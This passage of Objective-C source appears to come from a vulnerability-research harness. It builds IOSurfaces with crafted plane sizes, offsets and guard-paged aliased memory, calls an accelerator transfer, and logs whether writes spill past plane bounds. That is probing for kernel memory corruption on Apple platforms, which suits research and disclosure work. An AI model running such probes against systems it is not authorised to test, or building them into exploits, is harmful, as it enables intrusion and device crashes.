                    abProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef abSurf = IOSurfaceCreate((__bridge CFDictionaryRef)abProps);
                if (abSurf) {
                    size_t abSz = IOSurfaceGetAllocSize(abSurf);
                    size_t abPl = IOSurfaceGetPlaneCount(abSurf);
                    if (!uPtr && IOSurfaceLock(abSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(abSurf);
                        if (wb && abSz > 0) memset(wb, 0x11, abSz);
                        IOSurfaceUnlock(abSurf, 0, NULL);
                    }
                    if (abCases[ci].useAliasProt && uPtr && abCases[ci].protOff + abCases[ci].protLen <= abCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + abCases[ci].protOff, abCases[ci].protLen, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t abKr = (kern_return_t)0xe00002c7;
                    @try {
                        abKr = fTransfer(accel, curSrc, abSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; abKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (abCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:abCases[ci].allocSz];
                            size_t p0End = abCases[ci].p0Off + abCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < abCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = abCases[ci].p1Off + abCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < abCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = abCases[ci].protOff; ti < abCases[ci].protOff + abCases[ci].protLen && ti < abCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(abSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(abSurf);
                        if (wb && abSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:abSz];
                            size_t p0End = abCases[ci].p0Off + abCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < abSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = abCases[ci].p1Off + abCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < abSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(abSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *abLine = abCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           abCases[ci].tag, abSz, abPl, (unsigned)abKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           abCases[ci].tag, abSz, abPl, (unsigned)abKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:abLine];
                    [report appendFormat:@"%@\n", abLine];
                    CFRelease(abSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", abCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (abCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + abCases[ci].protOff, abCases[ci].protLen, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, abCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, abCases[ci].allocSz);
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src4096x16) CFRelease(src4096x16);
            if (src1024x16) CFRelease(src1024x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_WidthCutoffAndWriteCap) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src1024x16 = makeBgraSrc(1024, 16);
            IOSurfaceRef src4096x16 = makeBgraSrc(4096, 16);
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            struct KPWidthCutoffCase {
                const char *tag;
                int srcKind; // 0=1024x16, 1=4096x16, 2=16384x16
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                vm_prot_t aliasProt;
                size_t protOff;
                size_t protLen;
            };
            static const struct KPWidthCutoffCase wcCases[6] = {
                { "s16384_w65664_h16",    2, 65664, 16,  65664, 0, 1050624, 2162688,  525312, 3145728, NO,  VM_PROT_NONE,      0,     0 },
                { "s16384_w66560_h16",    2, 66560, 16,  66560, 0, 1064960, 2195456,  532480, 3276800, NO,  VM_PROT_NONE,      0,     0 },
                { "s16384_w67584_h16",    2, 67584, 16,  67584, 0, 1081344, 2228224,  540672, 3407872, NO,  VM_PROT_NONE,      0,     0 },
                { "s16384_w65600_b2w",    2, 65600, 16, 131200, 0, 2099200, 2099200, 1049600, 3162112, NO,  VM_PROT_NONE,      0,     0 },
                { "s1024_w8192_sameoff",  0,  8192, 16,   8192, 0,  131072,       0,   65536,  262144, NO,  VM_PROT_NONE,      0,     0 },
                { "u4096_w32768_ro_tail", 1, 32768, 16,  32768, 0,  524288,  589824,  262144,  917504, YES, VM_PROT_READ, 851968, 32768 }
            };
            for (size_t ci = 0; ci < sizeof(wcCases) / sizeof(wcCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", wcCases[ci].tag]];
                IOSurfaceRef curSrc = nil;
                if (wcCases[ci].srcKind == 2) curSrc = src16384x16;
                else if (wcCases[ci].srcKind == 1) curSrc = src4096x16;
                else curSrc = src1024x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", wcCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (wcCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, wcCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, wcCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, wcCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *wcProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(wcCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(wcCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(wcCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wcCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(wcCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wcCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(wcCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(wcCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wcCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(wcCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wcCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(wcCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(wcCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    wcProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef wcSurf = IOSurfaceCreate((__bridge CFDictionaryRef)wcProps);
                if (wcSurf) {
                    size_t wcSz = IOSurfaceGetAllocSize(wcSurf);
                    size_t wcPl = IOSurfaceGetPlaneCount(wcSurf);
                    if (!uPtr && IOSurfaceLock(wcSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(wcSurf);
                        if (wb && wcSz > 0) memset(wb, 0x11, wcSz);
                        IOSurfaceUnlock(wcSurf, 0, NULL);
                    }
                    if (wcCases[ci].useAliasProt && uPtr && wcCases[ci].protOff + wcCases[ci].protLen <= wcCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + wcCases[ci].protOff, wcCases[ci].protLen, FALSE, wcCases[ci].aliasProt);
                    }
                    kern_return_t wcKr = (kern_return_t)0xe00002c7;
                    @try {
                        wcKr = fTransfer(accel, curSrc, wcSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; wcKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (wcCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:wcCases[ci].allocSz];
                            size_t p0End = wcCases[ci].p0Off + wcCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < wcCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = wcCases[ci].p1Off + wcCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < wcCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = wcCases[ci].protOff; ti < wcCases[ci].protOff + wcCases[ci].protLen && ti < wcCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(wcSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(wcSurf);
                        if (wb && wcSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:wcSz];
                            size_t p0End = wcCases[ci].p0Off + wcCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < wcSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = wcCases[ci].p1Off + wcCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < wcSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(wcSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *wcLine = wcCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           wcCases[ci].tag, wcSz, wcPl, (unsigned)wcKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           wcCases[ci].tag, wcSz, wcPl, (unsigned)wcKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:wcLine];
                    [report appendFormat:@"%@\n", wcLine];
                    CFRelease(wcSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", wcCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (wcCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + wcCases[ci].protOff, wcCases[ci].protLen, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, wcCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, wcCases[ci].allocSz);
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src4096x16) CFRelease(src4096x16);
            if (src1024x16) CFRelease(src1024x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_ExactCutoffAndBprControl) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src4096x16 = makeBgraSrc(4096, 16);
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            struct KPExactEdgeCase {
                const char *tag;
                int srcKind; // 1=4096x16, 2=16384x16
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useDualProt;
                size_t prot0Off;
                size_t prot0Len;
                size_t prot1Off;
                size_t prot1Len;
            };
            static const struct KPExactEdgeCase eeCases[6] = {
                { "s16384_w65792_h16",        2, 65792, 16,  65792, 0, 1052672, 2162688,  526336, 3211264, NO,      0,     0,      0,     0 },
                { "s16384_w66048_h16",        2, 66048, 16,  66048, 0, 1056768, 2179072,  528384, 3244032, NO,      0,     0,      0,     0 },
                { "s16384_w66304_h16",        2, 66304, 16,  66304, 0, 1060864, 2195456,  530432, 3260416, NO,      0,     0,      0,     0 },
                { "s16384_w65536_b2w",        2, 65536, 16, 131072, 0, 2097152, 2097152, 1048576, 3145728, NO,      0,     0,      0,     0 },
                { "s16384_w65664_b2w",        2, 65664, 16, 131328, 0, 2113536, 2113536, 1064960, 3194880, NO,      0,     0,      0,     0 },
                { "u4096_w32768_dual_tail",   1, 32768, 16,  32768, 0,  524288,  589824,  262144,  917504, YES, 524288, 32768, 851968, 32768 }
            };
            for (size_t ci = 0; ci < sizeof(eeCases) / sizeof(eeCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", eeCases[ci].tag]];
                IOSurfaceRef curSrc = (eeCases[ci].srcKind == 2) ? src16384x16 : src4096x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", eeCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7;
                kern_return_t prot0Kr = (kern_return_t)0xe00002c7;
                kern_return_t prot1Kr = (kern_return_t)0xe00002c7;
                if (eeCases[ci].useDualProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, eeCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, eeCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, eeCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *eeProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(eeCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(eeCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(eeCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(eeCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(eeCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(eeCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(eeCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(eeCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(eeCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(eeCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(eeCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(eeCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(eeCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    eeProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef eeSurf = IOSurfaceCreate((__bridge CFDictionaryRef)eeProps);
                if (eeSurf) {
                    size_t eeSz = IOSurfaceGetAllocSize(eeSurf);
                    size_t eePl = IOSurfaceGetPlaneCount(eeSurf);
                    if (!uPtr && IOSurfaceLock(eeSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(eeSurf);
                        if (wb && eeSz > 0) memset(wb, 0x11, eeSz);
                        IOSurfaceUnlock(eeSurf, 0, NULL);
                    }
                    if (eeCases[ci].useDualProt && uPtr) {
                        if (eeCases[ci].prot0Off + eeCases[ci].prot0Len <= eeCases[ci].allocSz) {
                            prot0Kr = vm_protect(mach_task_self(), uPtr + eeCases[ci].prot0Off, eeCases[ci].prot0Len, FALSE, VM_PROT_READ);
                        }
                        if (eeCases[ci].prot1Off + eeCases[ci].prot1Len <= eeCases[ci].allocSz) {
                            prot1Kr = vm_protect(mach_task_self(), uPtr + eeCases[ci].prot1Off, eeCases[ci].prot1Len, FALSE, VM_PROT_NONE);
                        }
                    }
                    kern_return_t eeKr = (kern_return_t)0xe00002c7;
                    @try {
                        eeKr = fTransfer(accel, curSrc, eeSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; eeKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovr0 = 0, ovr1 = 0;
                    if (eeCases[ci].useDualProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:eeCases[ci].allocSz];
                            size_t p0End = eeCases[ci].p0Off + eeCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < eeCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = eeCases[ci].p1Off + eeCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < eeCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = eeCases[ci].prot0Off; ti < eeCases[ci].prot0Off + eeCases[ci].prot0Len && ti < eeCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovr0++;
                            }
                            for (size_t ti = eeCases[ci].prot1Off; ti < eeCases[ci].prot1Off + eeCases[ci].prot1Len && ti < eeCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovr1++;
                            }
                        }
                    } else if (IOSurfaceLock(eeSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(eeSurf);
                        if (wb && eeSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:eeSz];
                            size_t p0End = eeCases[ci].p0Off + eeCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < eeSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = eeCases[ci].p1Off + eeCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < eeSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(eeSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *eeLine = eeCases[ci].useDualProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x p0=0x%x p1=0x%x ovr=(%zu,%zu) runs=[%@] p0Tail=%@ p1Tail=%@",
                           eeCases[ci].tag, eeSz, eePl, (unsigned)eeKr, (unsigned)rmKr, (unsigned)prot0Kr, (unsigned)prot1Kr, ovr0, ovr1,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           eeCases[ci].tag, eeSz, eePl, (unsigned)eeKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:eeLine];
                    [report appendFormat:@"%@\n", eeLine];
                    CFRelease(eeSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", eeCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (eeCases[ci].useDualProt && uPtr) {
                    if (prot0Kr == KERN_SUCCESS) vm_protect(mach_task_self(), uPtr + eeCases[ci].prot0Off, eeCases[ci].prot0Len, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                    if (prot1Kr == KERN_SUCCESS) vm_protect(mach_task_self(), uPtr + eeCases[ci].prot1Off, eeCases[ci].prot1Len, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, eeCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, eeCases[ci].allocSz);
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src4096x16) CFRelease(src4096x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_EdgeStepAndOddBpr) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src4096x16 = makeBgraSrc(4096, 16);
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            struct KPEdgeStepCase {
                const char *tag;
                int srcKind; // 1=4096x16, 2=16384x16
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPEdgeStepCase esCases[6] = {
                { "s16384_w65696_h16",    2, 65696, 16,  65696, 0, 1051136, 2162688,  525568, 3211264 },
                { "s16384_w65728_h16",    2, 65728, 16,  65728, 0, 1051648, 2162688,  525824, 3211264 },
                { "s16384_w65760_h16",    2, 65760, 16,  65760, 0, 1052160, 2162688,  526080, 3211264 },
                { "s16384_w65664_b2w_h8", 2, 65664,  8, 131328, 0, 1064960, 1064960,  540672, 1605632 },
                { "s16384_w65792_b2w",    2, 65792, 16, 131584, 0, 2113536, 2113536, 1064960, 3178496 },
                { "s4096_w32768_b32896",  1, 32768, 16,  32896, 0,  526336,  589824,  263168,  917504 }
            };
            for (size_t ci = 0; ci < sizeof(esCases) / sizeof(esCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", esCases[ci].tag]];
                IOSurfaceRef curSrc = (esCases[ci].srcKind == 2) ? src16384x16 : src4096x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", esCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *esProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(esCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(esCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(esCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(esCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(esCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(esCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(esCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(esCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(esCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(esCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(esCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(esCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(esCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef esSurf = IOSurfaceCreate((__bridge CFDictionaryRef)esProps);
                if (esSurf) {
                    size_t esSz = IOSurfaceGetAllocSize(esSurf);
                    size_t esPl = IOSurfaceGetPlaneCount(esSurf);
                    if (IOSurfaceLock(esSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(esSurf);
                        if (wb && esSz > 0) memset(wb, 0x11, esSz);
                        IOSurfaceUnlock(esSurf, 0, NULL);
                    }
                    kern_return_t esKr = (kern_return_t)0xe00002c7;
                    @try {
                        esKr = fTransfer(accel, curSrc, esSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; esKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(esSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(esSurf);
                        if (wb && esSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:esSz];
                            size_t p0End = esCases[ci].p0Off + esCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < esSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = esCases[ci].p1Off + esCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < esSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(esSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *esLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        esCases[ci].tag, esSz, esPl, (unsigned)esKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:esLine];
                    [report appendFormat:@"%@\n", esLine];
                    CFRelease(esSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", esCases[ci].tag];
